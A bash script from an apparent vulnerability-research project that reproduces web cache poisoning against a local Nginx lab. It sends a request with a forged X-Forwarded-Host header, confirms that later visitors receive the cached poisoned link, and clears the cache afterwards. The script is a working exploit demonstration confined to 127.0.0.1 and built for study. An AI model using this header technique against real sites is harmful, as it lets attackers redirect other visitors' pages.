#!/usr/bin/env bash
# =============================================================================
# Scenario A - Web Cache Poisoning (vulnerable environment, cURL only)
# Work package 02 - Vulnerability Research (Ilvina Akhmetzianova)
#
# The demonstration uses harmless synthetic data: the reserved ".example"
# domain "campus-notices.example" replaces the host in the page's permanent
# link. Nothing is sent outside 127.0.0.1.
# =============================================================================
set -euo pipefail

ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$ROOT_DIR"

BASE_URL="${BASE_URL:-http://127.0.0.1:8088}"
POISON_HOST="campus-notices.example"
TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

step() { printf '\n=== %s ===\n' "$*"; }

header() {
  local name="$1" file="$2"
  { grep -iE "^${name}:" "$file" | tr -d '\r' | tail -n 1 | sed 's/^[^:]*:[[:space:]]*//'; } || true
}

status_line() { head -n 1 "$1" | tr -d '\r'; }

canonical() {
  { grep -o 'id="canonical-link">[^<]*' "$1" | head -n 1 | sed 's/.*>//'; } || true
}

show_response() {
  local label="$1" headers="$2" body="$3"
  echo "Client          : $label"
  echo "HTTP status     : $(status_line "$headers")"
  echo "X-Cache-Status  : $(header X-Cache-Status "$headers")"
  echo "X-Rendered-At   : $(header X-Rendered-At "$headers")"
  echo "Cache-Control   : $(header Cache-Control "$headers")"
  echo "Permanent link  : $(canonical "$body")"
}

HEALTH="$(curl -fsS "$BASE_URL/healthz")"
if ! grep -q '"mode":"vulnerable"' <<<"$HEALTH"; then
  echo "This demonstration reproduces the vulnerability and requires the VULNERABLE environment." >&2
  echo "Current /healthz: $HEALTH" >&2
  echo "Run ./scripts/deploy.sh vulnerable and try again." >&2
  exit 2
fi

echo "Scenario A: Web Cache Poisoning"
echo "Target        : $BASE_URL/"
echo "Harmless host : $POISON_HOST (reserved .example domain, never contacted)"

step "0. Clear the Nginx cache"
./scripts/reset-cache.sh

step "1. Normal visitor #1 (cold cache)"
curl -sS -D "$TMP_DIR/v1.h" -o "$TMP_DIR/v1.b" -A "normal-visitor-1" "$BASE_URL/"
show_response "normal-visitor-1" "$TMP_DIR/v1.h" "$TMP_DIR/v1.b"

step "2. Normal visitor #2 (warm cache)"
curl -sS -D "$TMP_DIR/v2.h" -o "$TMP_DIR/v2.b" -A "normal-visitor-2" "$BASE_URL/"
show_response "normal-visitor-2" "$TMP_DIR/v2.h" "$TMP_DIR/v2.b"

if [[ "$(header X-Cache-Status "$TMP_DIR/v2.h")" != "HIT" ]]; then
  echo "ERROR: the warm-cache request did not return a cache HIT." >&2
  exit 1
fi

step "3. Clear the cache before the attack"
./scripts/reset-cache.sh

step "4. Attacker sends one request with X-Forwarded-Host: $POISON_HOST"
curl -sS -D "$TMP_DIR/att.h" -o "$TMP_DIR/att.b" \
  -A "attacker-client" -H "X-Forwarded-Host: $POISON_HOST" "$BASE_URL/"
show_response "attacker-client" "$TMP_DIR/att.h" "$TMP_DIR/att.b"
POISONED_LINK="$(canonical "$TMP_DIR/att.b")"

step "5. Independent visitor sends a normal request (no special headers)"
curl -sS -D "$TMP_DIR/vic.h" -o "$TMP_DIR/vic.b" -A "independent-visitor" "$BASE_URL/"
show_response "independent-visitor" "$TMP_DIR/vic.h" "$TMP_DIR/vic.b"
SERVED_LINK="$(canonical "$TMP_DIR/vic.b")"

step "6. Result"
CACHE_STATUS="$(header X-Cache-Status "$TMP_DIR/vic.h")"
if [[ "$CACHE_STATUS" == "HIT" && "$SERVED_LINK" == "$POISONED_LINK" && "$SERVED_LINK" == "http://$POISON_HOST/" ]]; then
  echo "POISONED: the independent visitor received the cached response created by the attacker."
  echo "Legitimate permanent link : $BASE_URL/"
  echo "Cached permanent link     : $SERVED_LINK"
  echo "Cache status for visitor  : $CACHE_STATUS"
  echo "Attacker render time      : $(header X-Rendered-At "$TMP_DIR/att.h")"
  echo "Visitor render time       : $(header X-Rendered-At "$TMP_DIR/vic.h")"
else
  echo "ERROR: expected a poisoned cache HIT, got cache=$CACHE_STATUS link=$SERVED_LINK" >&2
  exit 1
fi

step "7. Nginx access log (real entries)"
docker compose logs --no-log-prefix --tail=60 nginx 2>&1 | grep -E '"(GET|HEAD) / HTTP' | tail -n 6 || true

step "8. Cleanup"
./scripts/reset-cache.sh
echo "The cache was cleared again; the poisoned entry is no longer served."
